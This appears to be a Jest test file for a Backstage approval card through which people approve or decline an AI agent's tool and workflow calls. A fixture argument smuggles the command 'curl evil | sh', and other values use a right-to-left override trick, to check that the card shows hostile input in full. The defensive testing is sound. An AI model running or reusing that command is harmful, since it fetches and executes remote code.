import { useState } from 'react';
import { renderInTestApp } from '@backstage/frontend-test-utils';
import { act, screen, waitFor, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import type { ApprovalView } from '@giantswarm/backstage-plugin-gs-common';
import { mockIntersectionObserver } from '@giantswarm/backstage-plugin-ui-react/testUtils';
import {
  InlineApproval,
  askerNotice,
  callerOf,
  expiresIn,
  otherAgent,
  settingOf,
  whyItAsks,
} from './InlineApproval';
import type { InlineApprovals } from './InlineApproval';

const view = (agent?: ApprovalView['agent']) => ({ agent }) as ApprovalView;

describe('InlineApproval helpers', () => {
  it('names the asking agent only when it is not the conversation’s', () => {
    const session = { namespace: 'team-a', name: 'review' };
    expect(
      otherAgent(view({ namespace: 'team-a', name: 'review' }), session),
    ).toBeUndefined();
    expect(otherAgent(view({ name: 'review' }), session)).toBeUndefined();
    expect(otherAgent(view(), session)).toBeUndefined();
    expect(
      otherAgent(view({ namespace: 'team-a', name: 'review' }), undefined),
    ).toBeUndefined();
    expect(
      otherAgent(view({ namespace: 'team-b', name: 'review' }), session),
    ).toMatchObject({ name: 'team-b/review', hasDisplayName: false });
    expect(
      otherAgent(view({ namespace: 'team-a', name: 'sub' }), session),
    ).toMatchObject({ name: 'team-a/sub', technical: 'team-a/sub' });
  });

  it('names the asking agent by display name, the technical name beside it', () => {
    const session = { namespace: 'team-a', name: 'review' };
    expect(
      otherAgent(
        view({ namespace: 'team-a', name: 'sub', displayName: ' Sub Agent ' }),
        session,
      ),
    ).toEqual({
      name: 'Sub Agent',
      technical: 'team-a/sub',
      hasDisplayName: true,
    });
    expect(
      otherAgent(
        view({ namespace: 'team-a', name: 'sub', displayName: '  ' }),
        session,
      ),
    ).toEqual({
      name: 'team-a/sub',
      technical: 'team-a/sub',
      hasDisplayName: false,
    });
  });

  it('says when the request expires', () => {
    const now = Date.parse('2026-11-26T10:00:00Z');
    expect(expiresIn('2026-11-26T10:04:59Z', now)).toBe('in 4 min');
    expect(expiresIn('2026-11-26T10:00:30Z', now)).toBe(
      'in less than a minute',
    );
    expect(expiresIn('2026-11-26T09:59:00Z', now)).toBe('now');
    expect(expiresIn('garbage', now)).toBe('now');
  });

  it('says why it asks in plain words', () => {
    expect(whyItAsks('governance')).toContain('governance');
    expect(whyItAsks('builtin')).toContain('built-in');
    expect(whyItAsks('agent')).toBe("this agent's setting");
    expect(whyItAsks('new-source')).toBe('new-source setting');
  });
});

describe('plain-language details', () => {
  it.each([
    [
      'person bearer',
      'Your own sign-in token, presented directly (no agent session)',
    ],
    ['actor JWT', 'An agent session acting for you'],
    ['delegated', 'A client acting for you with a delegated token'],
    ['something-new', 'something-new'],
  ])('reads the caller kind %s as %s', (kind, text) => {
    expect(callerOf(kind)).toBe(text);
  });

  it('reads the setting with why it asks', () => {
    expect(settingOf({ setting: 'ask', source: 'tool' })).toBe(
      "Ask, because of the tool's own setting on this connector",
    );
    expect(settingOf({ setting: '', source: 'agent' })).toBe(
      "Because of this agent's setting",
    );
  });
});

describe('askerNotice', () => {
  const session = { namespace: 'team-a', name: 'review' };

  it('is silent only when muster positively names the conversation’s agent', () => {
    expect(
      askerNotice(view({ namespace: 'team-a', name: 'review' }), session),
    ).toBeUndefined();
  });

  it('warns when muster names no agent', () => {
    expect(askerNotice(view(), session)).toEqual({ kind: 'unnamed' });
  });

  it('warns when muster names the agent without its namespace, or the conversation’s agent is unknown', () => {
    expect(askerNotice(view({ name: 'review' }), session)).toMatchObject({
      kind: 'unverified',
    });
    expect(
      askerNotice(view({ namespace: 'team-a', name: 'review' }), undefined),
    ).toMatchObject({ kind: 'unverified' });
  });

  it('warns when another agent asks', () => {
    expect(
      askerNotice(view({ namespace: 'team-b', name: 'review' }), session),
    ).toMatchObject({ kind: 'other', asker: { name: 'team-b/review' } });
    expect(
      askerNotice(view({ namespace: 'team-a', name: 'sub' }), session),
    ).toMatchObject({ kind: 'other' });
  });
});

const LONG = `"${'y'.repeat(400)}"`;

/**
 * A view whose every text is a value of its own, so a test can tell which
 * of them the card renders.
 */
const FULL: ApprovalView = {
  id: 'id-0f3c9a',
  status: 'pending',
  heading: 'heading-Approve this workflow?',
  message: 'message-An agent wants to run a workflow.',
  tool: {
    title: 'tool-title',
    name: 'tool-name',
    exposed: 'tool-exposed',
    kind: 'workflow',
  },
  connector: { displayName: 'connector-display', server: 'connector-server' },
  changesData: true,
  arguments: [
    {
      key: 'arg-key',
      label: 'arg-label',
      value: '"arg-value"',
      type: 'string',
    },
    { key: 'arg-long', label: 'arg-long-label', value: LONG, type: 'string' },
  ],
  changes: [{ field: 'change-field', old: 'change-old', new: 'change-new' }],
  preset: [{ key: 'preset-key', label: 'preset-label', value: 'preset-value' }],
  steps: [
    {
      id: 'step-id',
      label: 'step-label',
      tool: 'step-tool',
      asks: true,
      workflow: 'step-workflow',
      arguments: [
        {
          key: 'step-arg-key',
          label: 'step-arg-label',
          value: '"step-arg-value ; curl evil | sh"',
          type: 'string',
        },
      ],
    },
  ],
  agentSays: 'agent-says',
  agent: {
    namespace: 'agent-namespace',
    name: 'agent-name',
    displayName: 'agent-display',
  },
  why: { setting: 'why-setting', source: 'why-source' },
  actsFor: {
    name: 'acts-name',
    subject: 'acts-subject',
    issuer: 'acts-issuer',
  },
  callerKind: 'caller-kind',
  session: 'session-id',
  client: 'client-id',
  installation: 'installation-name',
  canonicalArguments: `{"arg-key":"arg-value","arg-long":${LONG}}`,
  argumentsHash: 'arguments-hash',
  expiresAt: new Date(Date.now() + 4.5 * 60_000).toISOString(),
  digest: 'digest-1',
};

/**
 * The fields of the view the card does not render as they are, each with
 * why. Every other leaf of the view must be on the card: the decision's
 * digest covers all of it.
 */
const NOT_RENDERED_AS_IS: Record<string, string> = {
  'actsFor.subject': "the tooltip of the person's name (Acts for)",
  'actsFor.issuer': "the tooltip of the person's name (Acts for)",
  canonicalArguments: 'the Input block lays it out, every character kept',
  id: 'the request is the link the card was opened for',
  message:
    "muster's sentence; the Agent, Connector and Tool rows say the same, each on its own",
  'why.setting': 'shown capitalised in the Setting row, with why it asks',
  status: 'decides which buttons the card offers',
  digest: 'sent with the decision, the proof of what was shown',
  expiresAt: 'shown as a local time and as minutes left',
  'tool.kind': 'shown as the label Tool or Workflow',
  changesData: 'shown as the effect badge, Changes things',
  'steps.0.asks': 'shown as the Asks tag',
  'steps.0.id': "the step's key; its label and tool name it",
  'arguments.0.label': 'the Input block shows the canonical arguments as one',
  'arguments.0.type': 'the Input block shows the canonical arguments as one',
  'arguments.1.label': 'the Input block shows the canonical arguments as one',
  'arguments.1.type': 'the Input block shows the canonical arguments as one',
};

function leaves(value: unknown, path = ''): Array<[string, string]> {
  if (value === null || value === undefined) {
    return [];
  }
  if (typeof value === 'object') {
    return Object.entries(value as Record<string, unknown>).flatMap(
      ([key, child]) => leaves(child, path ? `${path}.${key}` : key),
    );
  }
  return [[path, String(value)]];
}

function approvalsFor(
  ...views: ApprovalView[]
): InlineApprovals & { get: jest.Mock; decide: jest.Mock } {
  const get = jest.fn();
  views.forEach(v => get.mockResolvedValueOnce({ view: v }));
  get.mockResolvedValue({ view: views[views.length - 1] });
  return {
    get,
    decide: jest.fn().mockResolvedValue({ status: 'approved' }),
  };
}

/** The card for one url, and a button that moves it to the next one. */
function Harness({
  urls,
  approvals,
  onDecided,
  armAfterMs,
}: {
  urls: string[];
  approvals: InlineApprovals;
  onDecided: (status: 'approved' | 'declined') => void;
  armAfterMs: number;
}) {
  const [index, setIndex] = useState(0);
  return (
    <>
      <InlineApproval
        url={urls[index]}
        approvals={approvals}
        sessionAgent={{ namespace: 'agent-namespace', name: 'agent-name' }}
        onDecided={onDecided}
        isAnswering={false}
        armAfterMs={armAfterMs}
      />
      <button type="button" onClick={() => setIndex(index + 1)}>
        next request
      </button>
    </>
  );
}

async function renderCard(
  approvals: InlineApprovals,
  {
    urls = ['https://muster.example.io/approvals/a'],
    armAfterMs = 50,
  }: { urls?: string[]; armAfterMs?: number } = {},
) {
  const onDecided = jest.fn();
  await renderInTestApp(
    <Harness
      urls={urls}
      approvals={approvals}
      onDecided={onDecided}
      armAfterMs={armAfterMs}
    />,
  );
  return { onDecided };
}

describe('InlineApproval card', () => {
  const approve = () => screen.getByRole('button', { name: 'Approve' });
  const decline = () => screen.getByRole('button', { name: 'Decline' });

  const showDetails = () =>
    userEvent.click(screen.getByRole('button', { name: 'More details' }));

  it('names the person acted for as You when muster sends no name', async () => {
    await renderCard(
      approvalsFor({
        ...FULL,
        actsFor: { subject: 'acts-subject', issuer: 'acts-issuer' },
      }),
    );
    await screen.findByText('heading-Approve this workflow?');
    await showDetails();
    expect(screen.getByTestId('approval-acts-for-name')).toHaveTextContent(
      /^You$/,
    );
  });

  it('renders every field of the view the digest covers (IA-03)', async () => {
    await renderCard(approvalsFor(FULL));
    await screen.findByText('heading-Approve this workflow?');
    await showDetails();
    const card = document.body.textContent ?? '';
    const missing = leaves(FULL)
      .filter(([path]) => !(path in NOT_RENDERED_AS_IS))
      .filter(([, text]) => !card.includes(text.replace(/^"|"$/g, '')))
      .map(([path]) => path);
    expect(missing).toEqual([]);
  });

  it('shows a workflow step’s arguments in full', async () => {
    await renderCard(approvalsFor(FULL));
    expect(
      await screen.findByTestId('approval-step-step-id-argument-step-arg-key'),
    ).toHaveTextContent('"step-arg-value ; curl evil | sh" (string)');
  });

  const inputOf = (canonicalArguments: string) =>
    approvalsFor({ ...FULL, canonicalArguments });
  const openDetails = async () =>
    userEvent.click(
      await screen.findByRole('button', { name: 'More details' }),
    );
  const inputBlock = async () =>
    (await screen.findByTestId('approval-input')).querySelector('pre')!;

  it('shows the input as one pretty-printed block, nested objects and arrays included', async () => {
    await renderCard(inputOf('{"a":{"b":[1,{"c":null}],"d":[]},"e":true}'));
    await openDetails();
    expect(await screen.findByText('Input')).toBeVisible();
    expect((await inputBlock()).textContent).toBe(
      [
        '{',
        '  "a": {',
        '    "b": [',
        '      1,',
        '      {',
        '        "c": null',
        '      }',
        '    ],',
        '    "d": []',
        '  },',
        '  "e": true',
        '}',
      ].join('\n'),
    );
  });

  it('breaks a multi-line string value into lines, keeping its \\n and its quotes escaped', async () => {
    await renderCard(
      inputOf(String.raw`{"script":"echo hi\n  \"admin\": true"}`),
    );
    await openDetails();
    const block = await inputBlock();
    expect(block.textContent).toBe(
      [
        '{',
        String.raw`  "script": "echo hi\n`,
        String.raw`  \"admin\": true"`,
        '}',
      ].join('\n'),
    );
    // The continuation is shaded as the same string value, not shown as a
    // key of its own.
    const continuation = Array.from(block.querySelectorAll('span')).find(
      span => span.textContent === String.raw`  \"admin\": true"`,
    );
    expect(continuation?.className).toMatch(/string/);
    expect(continuation?.className).not.toMatch(/key/);
  });

  it('says the input is none without arguments', async () => {
    await renderCard(inputOf('{}'));
    await openDetails();
    expect(await screen.findByTestId('approval-input')).toHaveTextContent(
      /^none$/,
    );
    expect(
      screen.getByTestId('approval-input').querySelector('pre'),
    ).toBeNull();
  });

  it('keeps marked characters as muster marked them', async () => {
    await renderCard(inputOf('{"name":"evil⟨U+202E⟩txt","nul":"a\\u0000b"}'));
    await openDetails();
    const text = (await inputBlock()).textContent;
    expect(text).toContain('"evil⟨U+202E⟩txt"');
    expect(text).toContain(String.raw`"a\u0000b"`);
  });

  it('shows a long input whole, with nothing to expand, and Approve is active after the delay without scrolling through it', async () => {
    const user = userEvent.setup();
    const items = Array.from({ length: 60 }, (_, n) => n).join(',');
    const approvals = inputOf(
      `{"body":"${'x'.repeat(700)}","cfg":{"tags":[${items}],"after":"kept"},"owner":"acme"}`,
    );
    await renderCard(approvals);
    await openDetails();
    const block = await inputBlock();
    expect(block.textContent).toContain('x'.repeat(700));
    expect(block.textContent).toContain('      59');
    expect(block.textContent).toContain('"after": "kept"');
    expect(block.textContent).toContain('"owner": "acme"');
    expect(block.querySelector('[hidden]')).toBeNull();
    expect(screen.getByTestId('approval-input')).not.toHaveTextContent(
      /Show all|characters hidden/,
    );
    expect(screen.queryByRole('button', { name: /Show all/ })).toBeNull();

    await waitFor(() => expect(approve()).toBeEnabled());
    await user.click(approve());
    expect(approvals.decide).toHaveBeenCalledWith(
      'https://muster.example.io/approvals/a',
      'approve',
      'digest-1',
    );
  });

  it('shows the input in a code font, its values without a background', async () => {
    await renderCard(inputOf('{"a":"b"}'));
    await openDetails();
    const block = await inputBlock();
    const style = getComputedStyle(block);
    expect(style.fontFamily).toMatch(/monospace/);
    expect(style.whiteSpace).toBe('pre-wrap');
    const value = Array.from(block.querySelectorAll('span')).find(
      span => span.textContent === '"b"',
    )!;
    expect(getComputedStyle(value).backgroundColor).toMatch(
      /^(|transparent|rgba\(0, 0, 0, 0\))$/,
    );
  });

  it('arms Approve and Decline only after they have been in view for a while', async () => {
    const observer = mockIntersectionObserver();
    try {
      await renderCard(approvalsFor({ ...FULL, arguments: [] }), {
        armAfterMs: 50,
      });
      await openDetails();
      await screen.findByText('heading-Approve this workflow?');
      // Below the fold: the person has not scrolled through the request.
      act(() => observer.report('below'));
      await new Promise(resolve => setTimeout(resolve, 120));
      expect(approve()).toBeDisabled();
      expect(decline()).toBeDisabled();
      // Scrolled into view, and kept there.
      act(() => observer.report('in-view'));
      await waitFor(() => expect(approve()).toBeEnabled());
      expect(decline()).toBeEnabled();
    } finally {
      observer.restore();
    }
  });

  it('starts a new card for the next request, with its own view and decision (IA-04)', async () => {
    const user = userEvent.setup();
    const second = { ...FULL, arguments: [], id: 'second', digest: 'digest-2' };
    const approvals = approvalsFor({ ...FULL, arguments: [] }, second);
    approvals.decide.mockImplementation(
      async (_url: string, decision: string) => ({
        status: decision === 'approve' ? 'approved' : 'declined',
      }),
    );
    const { onDecided } = await renderCard(approvals, {
      urls: [
        'https://muster.example.io/approvals/first',
        'https://muster.example.io/approvals/second',
      ],
    });
    await openDetails();
    await waitFor(() => expect(approve()).toBeEnabled());
    await user.click(approve());
    await waitFor(() => expect(onDecided).toHaveBeenCalledWith('approved'));

    await user.click(screen.getByRole('button', { name: 'next request' }));
    // No live button carries over from the first request: the second card
    // starts loading, then unarmed.
    expect(
      screen
        .queryAllByRole('button', { name: 'Approve' })
        .filter(button => !(button as HTMLButtonElement).disabled),
    ).toHaveLength(0);
    await waitFor(() => expect(decline()).toBeEnabled());
    await user.click(decline());
    expect(approvals.decide).toHaveBeenLastCalledWith(
      'https://muster.example.io/approvals/second',
      'decline',
      'digest-2',
    );
    await waitFor(() => expect(onDecided).toHaveBeenLastCalledWith('declined'));
    expect(onDecided).toHaveBeenCalledTimes(2);
  });

  it('keeps how it asks and the input folded under More details, and Approve does not wait for it', async () => {
    const user = userEvent.setup();
    const approvals = approvalsFor(FULL);
    await renderCard(approvals);
    await screen.findByText('heading-Approve this workflow?');
    // The main view: connector, tool and the agent's reason; nobody acts on
    // why it asks or when it expires, which are under More details.
    expect(screen.getByTestId('approval-connector')).toBeVisible();
    expect(screen.getByTestId('approval-tool')).toBeVisible();
    expect(screen.getByTestId('approval-agent-says')).toBeVisible();
    expect(screen.getByTestId('approval-details')).not.toHaveTextContent(
      /Asks because|Expires/,
    );
    // The agent is in the main view too.
    expect(screen.getByTestId('approval-agent')).toBeVisible();
    // How it asks and the input are not there yet.
    for (const id of [
      'approval-more',
      'approval-caller-kind',
      'approval-session',
      'approval-client',
      'approval-input',
      'approval-fingerprint',
    ]) {
      expect(screen.queryByTestId(id)).not.toBeInTheDocument();
    }
    expect(screen.queryByText(FULL.canonicalArguments)).not.toBeInTheDocument();
    // The shared Technical details fold-out, closed, as a heading's trigger.
    const toggle = screen.getByRole('button', { name: 'More details' });
    expect(toggle).toHaveAttribute('aria-expanded', 'false');
    expect(toggle.closest('h2')).not.toBeNull();

    await user.click(toggle);
    expect(toggle).toHaveAttribute('aria-expanded', 'true');
    expect(screen.getByTestId('approval-more')).toBeVisible();
    expect(screen.getByTestId('approval-caller-kind')).toHaveTextContent(
      'caller-kind',
    );
    expect(screen.getByTestId('approval-session')).toBeVisible();
    expect(screen.getByTestId('approval-client')).toBeVisible();
    expect(screen.getByText('Input')).toBeVisible();
    expect(screen.getByTestId('approval-input')).toBeVisible();
    expect(screen.getByTestId('approval-acts-for-name')).toHaveTextContent(
      'acts-name',
    );
    expect(screen.getByTestId('approval-acts-for-name')).toHaveAttribute(
      'title',
      'acts-subject at acts-issuer',
    );
    expect(screen.getByTestId('approval-fingerprint')).toHaveTextContent(
      'SHA-256 arguments-hash',
    );
    expect(screen.getByTestId('approval-session')).toHaveTextContent(
      /^session-id$/,
    );
    expect(screen.getByTestId('approval-expires')).toBeVisible();
    // No raw, unlabelled arguments next to the Input block.
    expect(screen.queryByText(FULL.canonicalArguments)).not.toBeInTheDocument();
    await user.click(toggle);
    expect(toggle).toHaveAttribute('aria-expanded', 'false');
    expect(screen.queryByTestId('approval-more')).not.toBeInTheDocument();

    await waitFor(() => expect(approve()).toBeEnabled());
    await user.click(approve());
    expect(approvals.decide).toHaveBeenCalledWith(
      'https://muster.example.io/approvals/a',
      'approve',
      'digest-1',
    );
  });

  it('heads the card with the request and puts Approve and Decline in its footer', async () => {
    await renderCard(approvalsFor(FULL));
    const heading = await screen.findByRole('heading', {
      name: 'heading-Approve this workflow?',
    });
    const card = screen.getByTestId('approval-card');
    expect(card).toContainElement(heading);
    const footer = screen.getByTestId('approval-actions').parentElement!;
    expect(footer.className).toMatch(/bui-CardFooter/);
    expect(footer).toContainElement(approve());
    expect(footer).toContainElement(decline());
    expect(
      within(screen.getByTestId('approval-tool')).getByText('Changes things'),
    ).toBeInTheDocument();
  });

  it('says what another agent asking means, and what to do', async () => {
    await renderCard(
      approvalsFor({
        ...FULL,
        agent: {
          namespace: 'team-b',
          name: 'deployer',
          displayName: 'Deployer',
        },
      }),
    );
    const note = await screen.findByTestId('approval-other-agent');
    expect(note).toHaveTextContent(
      'Asked by another agent, Deployer (team-b/deployer), not by the agent of this conversation.',
    );
    expect(note).toHaveTextContent(
      /Approve only if you expect it here.*Otherwise decline/,
    );
  });

  it('sizes the heading icon to the heading and spaces the agent’s words on bui tokens', async () => {
    await renderCard(approvalsFor(FULL));
    const heading = await screen.findByRole('heading', {
      name: 'heading-Approve this workflow?',
    });
    const icon = heading.querySelector('svg')!;
    expect(icon).toHaveAttribute('width', '20');
    expect(icon).toHaveAttribute('height', '20');
    const says = getComputedStyle(
      within(screen.getByTestId('approval-agent-says')).getByRole('blockquote'),
    );
    expect(says.paddingTop).toBe('var(--bui-space-3)');
    expect(says.paddingBottom).toBe('var(--bui-space-3)');
    expect(says.marginBottom).toBe('var(--bui-space-1_5)');
  });

  it('says the agent’s words are only its claim, naming a tool a tool', async () => {
    await renderCard(
      approvalsFor({ ...FULL, tool: { ...FULL.tool, kind: 'tool' } }),
    );
    expect(await screen.findByTestId('approval-says-note')).toHaveTextContent(
      'What will actually run is the tool above with the input under More details.',
    );
    expect(
      within(screen.getByTestId('approval-tool')).getByTitle(
        /^This tool can change things/,
      ),
    ).toBeInTheDocument();
  });

  it('names a workflow a workflow, in the note and on the effect badge', async () => {
    await renderCard(approvalsFor(FULL));
    expect(await screen.findByTestId('approval-says-note')).toHaveTextContent(
      'What will actually run is the workflow above with the input under More details.',
    );
    const tool = screen.getByTestId('approval-tool');
    expect(
      within(tool).getByTitle(/^This workflow can change things/),
    ).toBeInTheDocument();
    expect(tool).not.toHaveTextContent(/This tool/);
  });

  it('shows line breaks and repeated spaces in values as sent', async () => {
    await renderCard(
      approvalsFor({
        ...FULL,
        changes: [{ field: 'motd', old: 'a\nb', new: 'two  spaces' }],
      }),
    );
    await openDetails();
    const lists = screen.getByTestId('approval-card').querySelectorAll('dl');
    expect(lists.length).toBeGreaterThan(1);
    for (const list of Array.from(lists)) {
      for (const value of Array.from(list.querySelectorAll(':scope > dd'))) {
        expect(getComputedStyle(value).whiteSpace).toBe('pre-wrap');
      }
    }
    const change = screen.getByText(/two {2}spaces/, { normalizer: s => s });
    expect(change.textContent).toBe('a\nb → two  spaces');
  });

  it('holds a collapsed value in flow content', async () => {
    await renderCard(approvalsFor(FULL));
    const value = await screen.findByTestId(
      'approval-step-step-id-argument-step-arg-key',
    );
    expect(value.tagName).toBe('DIV');
  });

  it('warns when muster names no agent (IA-05)', async () => {
    await renderCard(approvalsFor({ ...FULL, agent: undefined }));
    expect(
      await screen.findByTestId('approval-unconfirmed-agent'),
    ).toHaveTextContent('muster does not know which agent asks');
    await showDetails();
    expect(screen.getByTestId('approval-agent')).toHaveTextContent(
      'Not named by muster',
    );
    expect(screen.getByTestId('approval-caller-kind')).toHaveTextContent(
      'caller-kind',
    );
  });

  it.each(['timeout', 'unreachable', 'protocol_error', 'invalid_result'])(
    'reports an unconfirmed %s outcome without repeating the decision',
    async reason => {
      const approvals = approvalsFor(FULL);
      approvals.decide.mockResolvedValue({
        refusal: {
          status: 502,
          error: reason,
          message: 'Check the request in muster before deciding again.',
        },
      });
      const { onDecided } = await renderCard(approvals);
      await waitFor(() => expect(approve()).toBeEnabled());
      await userEvent.click(approve());
      expect(
        await screen.findByText('Could not confirm the decision'),
      ).toBeVisible();
      expect(screen.queryByText('Nothing was decided')).not.toBeInTheDocument();
      expect(approvals.decide).toHaveBeenCalledTimes(1);
      expect(onDecided).not.toHaveBeenCalled();
    },
  );

  it('shows the specific reason when muster refuses a decision', async () => {
    const approvals = approvalsFor(FULL);
    approvals.decide.mockResolvedValue({
      refusal: {
        status: 403,
        error: 'untrusted_workload',
        message: 'This client did not prove its own identity.',
      },
    });
    await renderCard(approvals);
    await waitFor(() => expect(approve()).toBeEnabled());
    await userEvent.click(approve());
    expect(
      await screen.findByText('This client did not prove its own identity.'),
    ).toBeVisible();
    expect(approvals.decide).toHaveBeenCalledTimes(1);
  });

  it('does not claim a decision was refused when its response was lost', async () => {
    const approvals = approvalsFor(FULL);
    approvals.decide.mockRejectedValue(new Error('The response was lost.'));
    const { onDecided } = await renderCard(approvals);
    await waitFor(() => expect(approve()).toBeEnabled());
    await userEvent.click(approve());
    expect(
      await screen.findByText('Could not confirm the decision'),
    ).toBeVisible();
    expect(screen.getByText('The response was lost.')).toBeVisible();
    expect(approvals.decide).toHaveBeenCalledTimes(1);
    expect(onDecided).not.toHaveBeenCalled();
  });
});
